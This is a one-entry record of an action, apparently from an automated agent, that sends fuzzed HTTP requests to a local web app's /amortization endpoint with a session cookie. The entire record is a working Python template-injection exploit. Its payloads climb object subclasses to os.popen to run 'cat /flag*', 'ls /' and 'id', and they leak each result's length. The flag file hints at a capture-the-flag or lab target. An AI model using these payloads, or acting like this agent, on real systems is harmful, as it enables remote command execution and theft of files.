# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":60,"max-requests":4,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%27).read().__len__()","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27ls%20/%27).read().__len__()","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27ls%20/%27).read().count(%27flag%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27id%27).read().__len__()"]}},"identifier":"os_popen_length_probe"}
```

